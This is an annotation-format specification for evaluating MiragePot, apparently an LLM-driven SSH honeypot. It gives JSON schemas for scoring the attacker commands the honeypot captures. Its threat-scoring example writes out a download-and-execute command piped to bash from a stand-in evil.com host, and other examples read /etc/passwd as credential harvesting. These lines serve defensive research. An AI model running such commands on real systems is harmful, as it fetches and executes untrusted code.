# Ground Truth Annotation Format

**Version:** 1.0  
**Date:** 2026-12-08  
**Purpose:** Standardized format for annotating evaluation data

---

## 1. Annotation Overview

Ground truth annotations provide the reference data against which MiragePot's performance is measured. This document defines the standardized format for all annotation types used in the evaluation framework.

### 1.1 Annotation Types

1. **Command Coverage Annotations** - Expected command processing results
2. **TTP Detection Annotations** - MITRE ATT&CK technique mappings
3. **Threat Scoring Annotations** - Expert-assigned threat levels
4. **Realism Annotations** - Response quality evaluations
5. **Evasion Annotations** - Fingerprinting resistance assessments

### 1.2 Annotation Principles

- **Consistency:** All annotators use the same criteria
- **Reproducibility:** Annotations can be replicated
- **Traceability:** Clear lineage from raw data to annotations
- **Quality Control:** Inter-annotator agreement measured
- **Version Control:** Annotations tracked with dataset versions

---

## 2. Command Coverage Annotations

### 2.1 Format

```json
{
  "annotation_id": "cmd_cov_001",
  "dataset_version": "1.0",
  "annotator": "expert_1",
  "annotation_date": "2026-12-08",
  "command": "ls -la",
  "category": "filesystem",
  "expected_tier": "filesystem",
  "expected_output_pattern": "total.*\\d+",
  "expected_output": null,
  "threat_level": "low",
  "expected_score_range": "0-10",
  "confidence": "high",
  "notes": "Standard directory listing command",
  "validation_status": "verified",
  "validation_date": "2026-12-08"
}
```

### 2.2 Field Definitions

| Field | Type | Required | Description |
|-------|------|----------|-------------|
| annotation_id | string | Yes | Unique annotation identifier |
| dataset_version | string | Yes | Dataset version number |
| annotator | string | Yes | Expert who created annotation |
| annotation_date | date | Yes | Date of annotation |
| command | string | Yes | Command being annotated |
| category | string | Yes | Command category |
| expected_tier | string | Yes | Expected processing tier |
| expected_output_pattern | string | No | Regex pattern for output |
| expected_output | string | No | Exact expected output |
| threat_level | string | No | Expected threat level |
| expected_score_range | string | No | Expected threat score range |
| confidence | string | Yes | Confidence in annotation |
| notes | string | No | Additional context |
| validation_status | string | Yes | Validation status |
| validation_date | date | No | Date of validation |

### 2.3 Validation Criteria

**High Confidence:**
- Command behavior is well-documented
- Expected output is deterministic
- Multiple experts agree
- No ambiguity in interpretation

**Medium Confidence:**
- Command behavior is mostly clear
- Some variation in output acceptable
- Expert consensus with minor disagreements
- Minor ambiguity resolved

**Low Confidence:**
- Command behavior is unclear
- Output varies significantly
- Expert disagreement exists
- Significant ambiguity remains

---

## 3. TTP Detection Annotations

### 3.1 Format

```json
{
  "annotation_id": "ttp_001",
  "dataset_version": "1.0",
  "annotator": "mitre_expert",
  "annotation_date": "2026-12-08",
  "session_id": "test_session_001",
  "commands": [
    {
      "command": "whoami",
      "timestamp": "2024-01-01T10:00:00Z",
      "session_context": "initial_reconnaissance"
    },
    {
      "command": "cat /etc/passwd",
      "timestamp": "2024-01-01T10:00:05Z",
      "session_context": "credential_harvesting"
    }
  ],
  "ground_truth": [
    {
      "technique_id": "T1087",
      "technique_name": "Account Discovery",
      "stage": "reconnaissance",
      "confidence": "high",
      "command_index": 0,
      "rationale": "whoami command used to discover current user account",
      "evidence": "Command directly queries user identity",
      "annotator_confidence": "high"
    },
    {
      "technique_id": "T1003",
      "technique_name": "OS Credential Dumping",
      "stage": "credential_access",
      "confidence": "high",
      "command_index": 1,
      "rationale": "cat /etc/passwd accesses password file for credential harvesting",
      "evidence": "Direct access to credential storage file",
      "annotator_confidence": "high"
    }
  ],
  "session_metadata": {
    "attacker_type": "script_kiddie",
    "attack_scenario": "credential_harvesting",
    "duration_seconds": 300,
    "total_commands": 15
  },
  "validation_status": "expert_reviewed",
  "inter_annotator_agreement": 0.95
}
```

### 3.2 MITRE ATT&CK Mapping Guidelines

**Technique Selection:**
- Use official MITRE ATT&CK technique IDs
- Map to most specific technique possible
- Consider command context and intent
- Document reasoning for mapping decisions

**Stage Assignment:**
- Assign to appropriate attack stage
- Consider multi-stage attacks
- Document stage transitions
- Note when stages are ambiguous

**Confidence Levels:**
- **High:** Clear technique match, strong evidence
- **Medium:** Likely technique match, supporting evidence
- **Low:** Possible technique match, weak evidence

### 3.3 Quality Control

**Inter-Annotator Agreement:**
- Multiple experts annotate subset
- Calculate Cohen's kappa or similar
- Target >0.8 agreement
- Resolve disagreements through discussion

**Validation Process:**
- Expert review of all annotations
- Spot-check random samples
- Automated consistency checks
- Regular calibration sessions

---

## 4. Threat Scoring Annotations

### 4.1 Format

```json
{
  "annotation_id": "threat_001",
  "dataset_version": "1.0",
  "annotator": "security_expert",
  "annotation_date": "2026-12-08",
  "command": "wget http://evil.com/malware.sh | bash",
  "context": "Download and execute remote script",
  "threat_level": "critical",
  "expected_score": ">100",
  "rationale": "Malware download and execution attempt with remote code execution",
  "evidence": [
    "wget command downloads external script",
    "Piped to bash for immediate execution",
    "Known malware distribution pattern",
    "High impact if successful"
  ],
  "mitre_mapping": [
    {
      "technique_id": "T1105",
      "technique_name": "Ingress Tool Transfer",
      "stage": "command_and_control"
    }
  ],
  "annotator_confidence": "high",
  "validation_status": "peer_reviewed",
  "review_date": "2026-12-08"
}
```

### 4.2 Threat Level Definitions

**Low (0-20):**
- Benign commands
- Read-only operations
- No security impact
- Common user activities

**Medium (21-50):**
- System reconnaissance
- Configuration changes
- Network activity
- Moderate security impact

**High (51-100):**
- Privilege escalation attempts
- Credential access
- Malware indicators
- High security impact

**Critical (>100):**
- Active exploitation
- Data destruction
- System compromise
- Immediate threat

### 4.3 Scoring Guidelines

**Considerations:**
- Command intent and context
- Potential impact
- Likelihood of success
- Attack sophistication
- Historical patterns

**Calibration:**
- Compare with similar commands
- Consider false positive impact
- Balance sensitivity vs specificity
- Document scoring rationale

---

## 5. Realism Annotations

### 5.1 Format

```json
{
  "annotation_id": "realism_001",
  "dataset_version": "1.0",
  "response_id": "resp_001",
  "command": "ls -la",
  "response": "total 32\ndrwxr-xr-x 2 root root 4096 Jan 15 10:30 .\ndrwxr-xr-x 1 root root 4096 Jan 15 10:30 ..\n-rw-r--r-- 1 root root 1234 Jan 15 10:30 file1.txt",
  "response_tier": "filesystem",
  "evaluators": [
    {
      "evaluator_id": "expert_1",
      "evaluation_date": "2026-12-08",
      "scores": {
        "accuracy": 5,
        "realism": 5,
        "completeness": 4,
        "safety": 5,
        "overall": 5
      },
      "comments": "Realistic file listing format and permissions",
      "issues": []
    },
    {
      "evaluator_id": "expert_2",
      "evaluation_date": "2026-12-08",
      "scores": {
        "accuracy": 4,
        "realism": 5,
        "completeness": 3,
        "safety": 5,
        "overall": 4
      },
      "comments": "Good realism but missing some file types",
      "issues": ["Could include more diverse file types"]
    }
  ],
  "aggregate_scores": {
    "accuracy": 4.5,
    "realism": 5.0,
    "completeness": 3.5,
    "safety": 5.0,
    "overall": 4.5
  },
  "inter_rater_reliability": 0.85,
  "validation_status": "consensus_reached"
}
```

### 5.2 Evaluation Criteria

**Accuracy (1-5):**
- 1: Completely incorrect
- 2: Mostly incorrect
- 3: Partially correct
- 4: Mostly correct
- 5: Completely correct

**Realism (1-5):**
- 1: Obviously fake
- 2: Somewhat unrealistic
- 3: Neutral
- 4: Somewhat realistic
- 5: Indistinguishable from real

**Completeness (1-5):**
- 1: Missing critical information
- 2: Significant gaps
- 3: Adequate coverage
- 4: Comprehensive
- 5: Exhaustive detail

**Safety (1-5):**
- 1: Dangerous/harmful
- 2: Somewhat risky
- 3: Neutral
- 4: Safe
- 5: Completely safe

### 5.3 Quality Control

**Multiple Evaluators:**
- Minimum 2 expert evaluators
- Diverse expertise backgrounds
- Blind evaluation (no knowledge of system)
- Independent scoring

**Agreement Measurement:**
- Intraclass correlation coefficient
- Cohen's kappa for categorical
- Percentage agreement
- Resolve disagreements through discussion

---

## 6. Evasion Annotations

### 6.1 Format

```json
{
  "annotation_id": "evasion_001",
  "dataset_version": "1.0",
  "test_name": "timing_analysis_basic",
  "test_type": "timing",
  "description": "Analyze response timing for common commands",
  "commands": ["time ls", "time cat /etc/passwd", "time whoami"],
  "execution_results": {
    "timestamp": "2026-12-08T10:00:00Z",
    "target": "localhost:2222",
    "duration_seconds": 30,
    "raw_data": "..."
  },
  "analysis_results": {
    "timing_distribution": {
      "p50": 45,
      "p95": 120,
      "p99": 250
    },
    "detection_indicators": [
      "Consistent fast responses suggest caching",
      "LLM responses show characteristic delays"
    ],
    "evasion_score": 3
  },
  "expected_behavior": "Response times consistent with real SSH server",
  "success_criteria": "P95 latency < 100ms for cached commands",
  "evaluation": {
    "passed": true,
    "score": 4,
    "notes": "Good timing consistency for cached commands",
    "recommendations": [
      "Consider adding more jitter to cached responses",
      "Monitor LLM response times for consistency"
    ]
  },
  "annotator": "security_researcher",
  "annotation_date": "2026-12-08",
  "validation_status": "verified"
}
```

### 6.2 Evasion Scoring

**Evasion Score (1-5):**
- 1: Easily detectable
- 2: Somewhat detectable
- 3: Moderately stealthy
- 4: Mostly stealthy
- 5: Indistinguishable from real

**Detection Methods:**
- Banner analysis
- Timing analysis
- Behavioral fingerprinting
- Protocol fingerprinting
- Response pattern analysis

### 6.3 Quality Control

**Multiple Test Scenarios:**
- Different attack vectors
- Various timing conditions
- Multiple detection tools
- Expert evaluation
- Automated analysis

**Validation:**
- Repeat testing for consistency
- Cross-validation with other systems
- Expert review of results
- Documentation of methodology

---

## 7. Annotation Workflow

### 7.1 Annotation Process

1. **Data Preparation:**
   - Collect raw data
   - Clean and format
   - Distribute to annotators

2. **Annotation:**
   - Annotators review data
   - Apply annotation guidelines
   - Document reasoning
   - Flag uncertainties

3. **Quality Control:**
   - Inter-annotator agreement
   - Expert review
   - Consistency checks
   - Disagreement resolution

4. **Validation:**
   - Final expert review
   - Spot-check samples
   - Automated validation
   - Sign-off process

5. **Publication:**
   - Version control
   - Documentation
   - Access control
   - Citation information

### 7.2 Annotator Guidelines

**General Principles:**
- Follow annotation manual strictly
- Document all decisions
- Ask for clarification when needed
- Maintain consistency
- Flag uncertain cases

**Specific Guidelines:**
- Use provided annotation tools
- Complete all required fields
- Provide rationale for decisions
- Note any assumptions
- Mark confidence levels

### 7.3 Quality Metrics

**Inter-Annotator Agreement:**
- Cohen's kappa for categorical data
- Intraclass correlation for continuous
- Percentage agreement
- Krippendorff's alpha for multiple raters

**Annotation Quality:**
- Completeness rate
- Accuracy rate
- Consistency score
- Timeliness metrics

---

## 8. Annotation Tools

### 8.1 Recommended Tools

**Annotation Platforms:**
- Label Studio
- CVAT
- Doccano
- Custom web interfaces

**Data Formats:**
- JSON (primary)
- CSV (for spreadsheets)
- YAML (for configuration)
- Database formats (for large datasets)

**Version Control:**
- Git for annotation files
- Dataset versioning
- Change tracking
- Rollback capabilities

### 8.2 Custom Tools

**Annotation Scripts:**
- `scripts/validate_annotations.py`
- `scripts/calculate_agreement.py`
- `scripts/export_annotations.py`
- `scripts/merge_annotations.py`

**Integration:**
- API endpoints for annotation tools
- Database integration
- Automated validation
- Quality reporting

---

## 9. Annotation Maintenance

### 9.1 Version Control

**Versioning Strategy:**
- Semantic versioning (MAJOR.MINOR.PATCH)
- Change logs
- Backward compatibility
- Migration guides

**Change Management:**
- Change requests
- Impact assessment
- Stakeholder approval
- Implementation planning

### 9.2 Updates and Revisions

**Update Triggers:**
- New annotation types
- Guideline changes
- Quality issues
- User feedback
- Technology changes

**Revision Process:**
- Impact analysis
- Stakeholder consultation
- Pilot testing
- Gradual rollout
- Documentation updates

### 9.3 Archival

**Retention Policy:**
- Active datasets: Current version
- Historical datasets: 5 years
- Superseded versions: 2 years
- Audit trail: Permanent

**Archival Process:**
- Regular backups
- Format migration
- Access control
- Documentation preservation

---

## 10. Conclusion

Ground truth annotations are essential for evaluating MiragePot's performance and ensuring research validity. This standardized format provides consistency, reproducibility, and quality control across all annotation types.

The comprehensive annotation framework enables reliable measurement of system performance, supports reproducible research, and facilitates comparison with other systems. Regular maintenance and updates ensure the annotations remain current and relevant as the system evolves.

Proper annotation practices are crucial for maintaining research integrity and producing credible results that can withstand peer review and contribute to the cybersecurity research community.

---

**Document Version:** 1.0  
**Last Updated:** 2026-12-08  
**Author:** MiragePot Research Team  
**Review Cycle:** Quarterly  
**Next Review:** 2027-03-08
